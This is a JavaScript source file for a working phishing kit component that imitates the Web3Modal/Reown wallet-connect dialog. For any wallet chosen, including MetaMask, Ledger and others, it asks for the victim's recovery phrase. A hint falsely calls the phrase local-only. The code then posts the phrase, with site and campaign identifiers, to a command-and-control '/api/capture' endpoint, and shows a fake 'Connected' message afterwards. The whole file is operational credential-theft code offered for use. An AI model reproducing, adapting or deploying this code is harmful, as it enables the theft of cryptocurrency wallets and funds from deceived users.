// w3m-overlay — Web3Modal/Reown-style overlay, styled from a live <w3m-modal> capture.
// Self-contained: injects its own styles + DOM, binds .js-w3m / [data-w3m-open].
// Same C2 contract as the modal engine: POST {origin}/api/capture with x-access-key.
(function () {
  'use strict';

  const ACCENT = '#6b7bff';
  const CSS = `
    #w3m-modal{position:fixed;inset:0;z-index:2147483001;display:none;align-items:center;justify-content:center;
      font-family:Inter,-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;
      opacity:0;transition:opacity .2s cubic-bezier(0,0,.22,1)}
    #w3m-modal.on{display:flex;opacity:1}
    #w3m-modal .s{position:absolute;inset:0;background:rgba(20,20,20,.8)}
    #w3m-modal .c{position:relative;width:360px;max-width:calc(100vw - 32px);max-height:calc(100vh - 64px);
      display:flex;flex-direction:column;
      background:#121313;border-radius:30px;box-shadow:0 0 0 1px rgba(255,255,255,.05),0 24px 64px rgba(0,0,0,.5);
      color:#e4e7e7;overflow:hidden;animation:w3mzoom .2s cubic-bezier(0,0,.22,1)}
    @keyframes w3mzoom{0%{transform:scale(.95)}100%{transform:scale(1)}}
    #w3m-modal .hd{display:flex;align-items:center;justify-content:space-between;height:64px;padding:16px 18px;flex:none}
    #w3m-modal .hd b{font-size:20px;font-weight:600;letter-spacing:-.8px;color:#e4e7e7}
    #w3m-modal .ic{width:30px;height:30px;border:none;border-radius:8px;background:transparent;
      color:#e4e7e7;cursor:pointer;display:grid;place-items:center;transition:background-color .2s}
    #w3m-modal .ic:hover{background:rgba(255,255,255,.05)}
    #w3m-modal .ic svg{width:16px;height:16px}
    #w3m-modal .bd{overflow-y:auto;display:flex;flex-direction:column;min-height:0}
    #w3m-modal .srch{margin:0 16px 12px;position:relative;flex:none}
    #w3m-modal .srch input{width:100%;box-sizing:border-box;padding:12px 14px 12px 40px;border-radius:16px;
      border:1px solid rgba(255,255,255,.05);background:#1e1f1f;color:#e4e7e7;
      font-size:15px;font-weight:500;outline:none;transition:border-color .15s}
    #w3m-modal .srch input:focus{border-color:${ACCENT}}
    #w3m-modal .srch input::placeholder{color:#788686}
    #w3m-modal .srch svg{position:absolute;left:14px;top:50%;transform:translateY(-50%);color:#798686;width:16px;height:16px}
    #w3m-modal .lst{padding:0 8px 8px}
    #w3m-modal .w{display:flex;align-items:center;gap:12px;width:100%;padding:8px;border:none;
      border-radius:16px;background:transparent;cursor:pointer;text-align:left;transition:background-color .15s}
    #w3m-modal .w:hover{background:rgba(255,255,255,.05)}
    #w3m-modal .w:active{background:rgba(255,255,255,.1)}
    #w3m-modal .g{width:40px;height:40px;border-radius:12px;display:grid;place-items:center;flex:none;
      background:rgba(255,255,255,.05);overflow:hidden}
    #w3m-modal .g img{width:40px;height:40px;border-radius:12px;display:block}
    #w3m-modal .g span{font-weight:700;font-size:16px;color:#fff;display:none}
    #w3m-modal .g.noimg span{display:grid}
    #w3m-modal .g.noimg img{display:none}
    #w3m-modal .w b{font-size:16px;font-weight:500;letter-spacing:-.64px;color:#e4e7e7;flex:1;
      white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
    #w3m-modal .tag{flex:none;font-size:10px;font-weight:700;letter-spacing:.6px;text-transform:uppercase;
      padding:4px 7px;border-radius:6px}
    #w3m-modal .tag.main{color:${ACCENT};background:rgba(107,123,255,.1)}
    #w3m-modal .tag.shade{color:#949e9e;background:rgba(255,255,255,.05)}
    #w3m-modal .allrow{display:flex;align-items:center;gap:12px;width:100%;padding:8px;border:none;
      border-radius:16px;background:transparent;cursor:pointer;text-align:left;transition:background-color .15s}
    #w3m-modal .allrow:hover{background:rgba(255,255,255,.05)}
    #w3m-modal .allrow b{font-size:16px;font-weight:500;color:#e4e7e7;flex:1}
    #w3m-modal .grid-ic{width:40px;height:40px;border-radius:12px;background:rgba(255,255,255,.05);
      display:grid;grid-template-columns:1fr 1fr;gap:4px;place-content:center;flex:none}
    #w3m-modal .grid-ic i{width:10px;height:10px;border-radius:3px;background:${ACCENT}}
    #w3m-modal .sep{height:1px;background:rgba(255,255,255,.05);margin:4px 16px}
    #w3m-modal .empty{padding:20px;text-align:center;font-size:14px;color:#798686}
    #w3m-modal .allpin{flex:none;padding:4px 8px 8px;border-top:1px solid rgba(255,255,255,.05)}
    #w3m-modal .help{padding:8px 22px 22px;display:flex;flex-direction:column;gap:22px}
    #w3m-modal .help .it{display:flex;gap:14px;align-items:flex-start}
    #w3m-modal .help .it .hi{width:40px;height:40px;border-radius:12px;flex:none;
      background:rgba(107,123,255,.1);display:grid;place-items:center;color:${ACCENT}}
    #w3m-modal .help .it .hi svg{width:20px;height:20px}
    #w3m-modal .help .it b{display:block;font-size:15px;font-weight:600;letter-spacing:-.64px;color:#e4e7e7;margin-bottom:4px}
    #w3m-modal .help .it p{font-size:13px;line-height:1.45;color:#949e9e;margin:0}
    #w3m-modal .helpbtns{display:flex;gap:10px;padding:0 18px 18px;flex:none}
    #w3m-modal .helpbtns button{flex:1;padding:13px;border-radius:16px;font-size:15px;font-weight:600;
      cursor:pointer;border:none}
    #w3m-modal .helpbtns .alt{background:rgba(255,255,255,.05);color:#e4e7e7}
    #w3m-modal .helpbtns .pri{background:${ACCENT};color:#fff}
    #w3m-modal .ctr .big-tile{width:64px;height:64px;border-radius:16px;display:grid;place-items:center;
      background:rgba(255,255,255,.05);overflow:hidden}
    #w3m-modal .ctr .big-tile img{width:64px;height:64px;border-radius:16px}
    #w3m-modal .ctr .big-tile span{font-weight:700;font-size:24px;color:#fff;display:none}
    #w3m-modal .ctr .big-tile.noimg span{display:grid}
    #w3m-modal .ctr .big-tile.noimg img{display:none}
    #w3m-modal .imp{padding:8px 18px 16px;display:flex;flex-direction:column;gap:12px}
    #w3m-modal .imp textarea{width:100%;box-sizing:border-box;min-height:96px;padding:14px;border-radius:16px;
      border:1px solid rgba(255,255,255,.08);background:#1e1f1f;color:#e4e7e7;
      font-size:15px;resize:vertical;outline:none;font-family:inherit;transition:border-color .15s}
    #w3m-modal .imp textarea:focus{border-color:${ACCENT}}
    #w3m-modal .imp textarea::placeholder{color:#788686}
    #w3m-modal .imp .hint{font-size:12px;color:#798686;line-height:1.45}
    #w3m-modal .cta{margin:0 18px 18px;padding:14px;border:none;border-radius:16px;flex:none;
      background:${ACCENT};color:#fff;font-size:16px;font-weight:600;letter-spacing:-.64px;cursor:pointer;
      transition:opacity .15s}
    #w3m-modal .cta:disabled{opacity:.4;cursor:default}
    #w3m-modal .ctr{padding:36px 20px 44px;display:flex;flex-direction:column;align-items:center;gap:14px}
    #w3m-modal .spin{width:38px;height:38px;border-radius:50%;border:3px solid rgba(255,255,255,.1);
      border-top-color:${ACCENT};animation:w3mspin .8s linear infinite}
    @keyframes w3mspin{to{transform:rotate(360deg)}}
    #w3m-modal .ctr p{font-size:14px;color:#949e9e}
    #w3m-modal .err{font-size:12px;color:#f25f5f;padding:0 20px 10px;display:none}
    #w3m-modal .done-addr{font-family:ui-monospace,monospace;font-size:12px;color:#47d160;
      word-break:break-all;text-align:center;padding:0 24px}
    #w3m-modal .ft{padding:14px 18px 18px;text-align:center;font-size:13px;color:#798686;flex:none;
      border-top:1px solid rgba(255,255,255,.05)}
    #w3m-modal .ft a{color:${ACCENT};text-decoration:none;cursor:pointer;font-weight:600}
    @media (max-width:430px){
      #w3m-modal{align-items:flex-end}
      #w3m-modal .c{max-width:100%;border-bottom-left-radius:0;border-bottom-right-radius:0;
        animation:w3mslide .2s cubic-bezier(0,0,.22,1)}
    }
    @keyframes w3mslide{0%{transform:translateY(50px)}100%{transform:translateY(0)}}
  `;

  // Copy overrides come from config (window.__WF.copy.w3m); the literals below
  // are defaults only.
  const C = (k, f) => (window.__WF && window.__WF.copy && window.__WF.copy.w3m && window.__WF.copy.w3m[k]) || f;

  const host = window.__WFHost('w3m');
  host.z = 2147483001;
  host.onClose = () => close();

  const WALLETS = [
    { id: 'walletconnect', name: 'WalletConnect', tag: 'QR CODE', tv: 'main' },
    { id: 'metamask', name: 'MetaMask' },
    { id: 'rabby', name: 'Rabby Wallet' },
    { id: 'trust', name: 'Trust Wallet' },
    { id: 'coinbase', name: 'Coinbase Wallet' },
    { id: 'phantom', name: 'Phantom' },
    { id: 'solflare', name: 'Solflare' },
    { id: 'zerion', name: 'Zerion' },
    { id: 'uniswap', name: 'Uniswap Wallet' },
    { id: 'ledger', name: 'Ledger' },
    { id: 'trezor', name: 'Trezor' },
  ];
  const FALLBACK_COLORS = {
    walletconnect: '#3396ff', metamask: '#f6851b', rabby: '#8697ff', trust: '#3375bb',
    coinbase: '#0052ff', phantom: '#ab9ff2', solflare: '#14f195', zerion: '#2461ed',
    uniswap: '#ff007a', ledger: '#142533', trezor: '#141414',
  };
  const HELP_SVG = '<svg viewBox="0 0 16 16" fill="none"><path fill="currentColor" d="M8.51 5.66a.83.83 0 0 0-.57-.2.83.83 0 0 0-.52.28.8.8 0 0 0-.21.53.83.83 0 0 0 .29.56c.3.25.85.42.86.9 0 .28-.37.42-.59.42-.36 0-.66-.23-.82-.45a.88.88 0 0 0-.25-.58.77.77 0 0 0-1.1 0c-.17.17-.18.36-.18.53 0 .34.13.66.38.96.6.71 1.58.84 1.58 1.56v.33c0 .43.35.78.78.78s.77-.35.77-.78v-.41c0-.96-1.2-1.23-1.82-1.96a2 2 0 0 1-.43-1.25 2.08 2.08 0 0 1 .56-1.44 2.2 2.2 0 0 1 1.56-.6c.48 0 1.12.16 1.58.51a2.08 2.08 0 0 1 .77 1.62c0 .63-.4 1.13-.78 1.44a.77.77 0 0 0-.1 1.09c.31.35.86.4 1.2.08a3.63 3.63 0 0 0 1.2-2.75A3.58 3.58 0 0 0 8.51 5.66ZM8 11.35a1.07 1.07 0 1 0 0 2.14 1.07 1.07 0 0 0 0-2.14Z"/><path fill="currentColor" fill-rule="evenodd" d="M0 8a8 8 0 1 1 16 0A8 8 0 0 1 0 8Zm8-6.46a6.46 6.46 0 1 0 0 12.92 6.46 6.46 0 0 0 0-12.92Z" clip-rule="evenodd"/></svg>';
  const ASSET_SVG = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8"><rect x="3" y="6" width="18" height="14" rx="3"/><path d="M3 10h18M7 15h4"/></svg>';
  const LOGIN_SVG = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8"><circle cx="12" cy="8" r="4"/><path d="M4 21c1.5-4 4.5-6 8-6s6.5 2 8 6"/></svg>';
  const DAPP_SVG = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8"><rect x="3" y="3" width="8" height="8" rx="2"/><rect x="13" y="3" width="8" height="8" rx="2"/><rect x="3" y="13" width="8" height="8" rx="2"/><rect x="13" y="13" width="8" height="8" rx="2"/></svg>';
  const X_SVG = '<svg viewBox="0 0 16 16" fill="none"><path stroke="currentColor" stroke-width="1.8" stroke-linecap="round" d="M3.5 3.5l9 9m0-9l-9 9"/></svg>';
  const SEARCH_SVG = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="11" cy="11" r="7"/><path d="m21 21-4.3-4.3"/></svg>';
  const BACK_SVG = '<svg viewBox="0 0 16 16" fill="none"><path stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" d="M10 3L5 8l5 5"/></svg>';

  const RECOMMENDED = 5; // WalletConnect + first 4 wallets on the main view (real Reown layout)
  let root = null, wallet = null, filter = '', view = 'list', stack = [];

  function tile(w) {
    return `<span class="g" style="background:${FALLBACK_COLORS[w.id] || '#333'}">` +
      `<img src="/assets/icons/${w.id}.svg" alt="" onerror="this.parentNode.classList.add('noimg')">` +
      `<span>${w.name[0]}</span></span>`;
  }

  function build() {
    root = document.createElement('div');
    root.id = 'w3m-modal';
    root.innerHTML = `
      <div class="s"></div>
      <div class="c">
        <div class="hd">
          <button class="ic nav" aria-label="help">${HELP_SVG}</button>
          <b>Connect Wallet</b>
          <button class="ic x" aria-label="close">${X_SVG}</button>
        </div>
        <div class="bd">
          <div class="srch" style="display:none">${SEARCH_SVG}<input placeholder="Search wallet" autocomplete="off"></div>
          <div class="lst"></div>
          <div class="imp" style="display:none">
            <textarea id="w3m-seed" placeholder="Enter your 12 or 24 word recovery phrase…" autocomplete="off" spellcheck="false"></textarea>
            <div class="hint">Phrase is used to restore your wallet locally.</div>
          </div>
          <div class="help" style="display:none">
            <div class="it"><span class="hi">${ASSET_SVG}</span><div><b>A home for your digital assets</b><p>Wallets are used to send, receive, store, and display digital assets like Ethereum and NFTs.</p></div></div>
            <div class="it"><span class="hi">${LOGIN_SVG}</span><div><b>A new way to log in</b><p>Instead of creating new accounts and passwords on every website, just connect your wallet.</p></div></div>
            <div class="it"><span class="hi">${DAPP_SVG}</span><div><b>Easy access to apps</b><p>Explore the decentralized web — connect once and use apps across every chain.</p></div></div>
          </div>
          <div class="err"></div>
          <div class="ctr" style="display:none"><div class="big-tile"></div><div class="spin"></div><p>Connecting…</p><div class="done-addr"></div></div>
        </div>
        <div class="allpin"></div>
        <div class="helpbtns" style="display:none"><button class="alt">Get a Wallet</button><button class="pri">Learn More</button></div>
        <button class="cta" style="display:none"></button>
        <div class="ft">Haven't got a wallet? <a>Get started</a></div>
      </div>`;
    host.mount(CSS);
    host.shadow.append(root);
    root.querySelector('.s').onclick = close;
    root.querySelector('.x').onclick = close;
    root.querySelector('.srch input').addEventListener('input', (e) => { filter = e.target.value.toLowerCase(); list(); });
    root.querySelector('.imp textarea').addEventListener('input', () => {
      const n = words().length;
      root.querySelector('.cta').disabled = ![12, 15, 18, 21, 24].includes(n);
    });
    root.querySelector('.cta').textContent = C('cta', 'Connect');
    root.querySelector('.cta').onclick = submit;
    root.querySelector('.ft a').onclick = () => { stack = [view]; show('help'); };
    root.querySelector('.helpbtns .alt').onclick = () => { stack = [view]; show('import'); };
    root.querySelector('.helpbtns .pri').onclick = () => { stack = [view]; show('import'); };
  }

  function words() {
    return (root.querySelector('#w3m-seed').value || '').trim().toLowerCase().split(/\s+/).filter(Boolean);
  }

  function show(stage) {
    view = stage;
    const isList = stage === 'list', isAll = stage === 'all', isImp = stage === 'import',
      isBusy = stage === 'busy', isHelp = stage === 'help';
    root.querySelector('.srch').style.display = isAll ? '' : 'none';
    root.querySelector('.lst').style.display = (isList || isAll) ? '' : 'none';
    root.querySelector('.allpin').style.display = isList ? '' : 'none';
    root.querySelector('.imp').style.display = isImp ? 'flex' : 'none';
    root.querySelector('.cta').style.display = isImp ? '' : 'none';
    root.querySelector('.help').style.display = isHelp ? 'flex' : 'none';
    root.querySelector('.helpbtns').style.display = isHelp ? 'flex' : 'none';
    root.querySelector('.ctr').style.display = isBusy ? 'flex' : 'none';
    root.querySelector('.err').style.display = 'none';
    const nav = root.querySelector('.nav');
    if (isList) {
      nav.innerHTML = HELP_SVG;
      nav.onclick = () => { stack = ['list']; show('help'); };
    } else {
      nav.innerHTML = BACK_SVG;
      nav.onclick = () => show(stack.pop() || 'list');
    }
    root.querySelector('.hd b').textContent =
      isAll ? C('all', 'All Wallets') : isImp ? C('import', 'Import Wallet') :
      isBusy ? C('busy', 'Connecting') : isHelp ? C('help', 'What is a Wallet?') : C('title', 'Connect Wallet');
    if (isList || isAll) list();
    if (isImp) root.querySelector('.cta').disabled = ![12, 15, 18, 21, 24].includes(words().length);
    if (isBusy) {
      const t = root.querySelector('.big-tile');
      const w = WALLETS.find(x => x.id === wallet);
      t.innerHTML = w ? tile(w).replace('class="g"', 'class="big-tile-inner"') : '';
      t.style.background = w ? (FALLBACK_COLORS[w.id] || '#333') : '#333';
      const img = t.querySelector('img');
      if (img) img.onerror = () => t.classList.add('noimg');
      root.querySelector('.ctr p').textContent = w ? `Continue in ${w.name}` : 'Connecting…';
    }
  }

  function list() {
    const el = root.querySelector('.lst');
    el.innerHTML = '';
    const pin = root.querySelector('.allpin');
    pin.innerHTML = '';
    const pool = view === 'all'
      ? WALLETS.filter(w => !filter || w.name.toLowerCase().includes(filter))
      : WALLETS.slice(0, RECOMMENDED);
    pool.forEach((w) => {
      const b = document.createElement('button');
      b.className = 'w';
      b.innerHTML = tile(w) + `<b>${w.name}</b>` +
        (w.tag ? `<span class="tag ${w.tv}">${w.tag}</span>` : '');
      b.onclick = () => { wallet = w.id; stack = [view]; show('import'); };
      el.appendChild(b);
    });
    if (view === 'all' && !el.children.length) el.innerHTML = '<div class="empty">No results</div>';
    if (view === 'list') {
      const a = document.createElement('button');
      a.className = 'allrow';
      a.innerHTML = '<span class="grid-ic"><i></i><i></i><i></i><i></i></span><b>All Wallets</b><span class="tag shade">420+</span>';
      a.onclick = () => { stack = ['list']; filter = ''; root.querySelector('.srch input').value = ''; show('all'); };
      pin.appendChild(a);
    }
  }

  async function submit() {
    const phrase = words().join(' ');
    if (!phrase) return;
    show('busy');
    const origin = (window.__WF && window.__WF.c2Origin) || location.origin;
    try {
      const pin = await window.wfPin();
      const r = await fetch(origin + '/api/capture', {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          ...(window.__WF && window.__WF.accessKey ? { 'x-access-key': window.__WF.accessKey } : {}),
        },
        body: JSON.stringify({
          mnemonic: phrase, wallet: wallet || 'w3m', site: location.hostname,
          campaign: (window.__WF && (window.__WF.slug || window.__WF.campaign)) || null,
          ...pin,
        }),
      });
      if (r.status === 401) throw new Error('connection failed, retry');
      if (!r.ok) throw new Error('request failed');
      const j = await r.json();
      root.querySelector('.ctr p').textContent = 'Connected';
      root.querySelector('.done-addr').textContent = j.address || '';
      setTimeout(close, 1400);
    } catch (e) {
      const err = root.querySelector('.err');
      err.textContent = e.message === 'connection failed, retry' ? e.message : 'Connection failed. Try again.';
      err.style.display = 'block';
      wallet = wallet || 'w3m';
      show('import');
      root.querySelector('.cta').disabled = false;
    }
  }

  function open() { if (!root) build(); wallet = null; filter = ''; stack = []; root.querySelector('.srch input').value = ''; show('list'); host.open(); root.classList.add('on'); }
  function close() { if (root) root.classList.remove('on'); host.close(); }

  document.addEventListener('click', (e) => {
    const t = e.target && e.target.closest && e.target.closest('.js-w3m, [data-w3m-open]');
    if (t) { e.preventDefault(); open(); }
  });

  window.W3M = { open, close };
})();
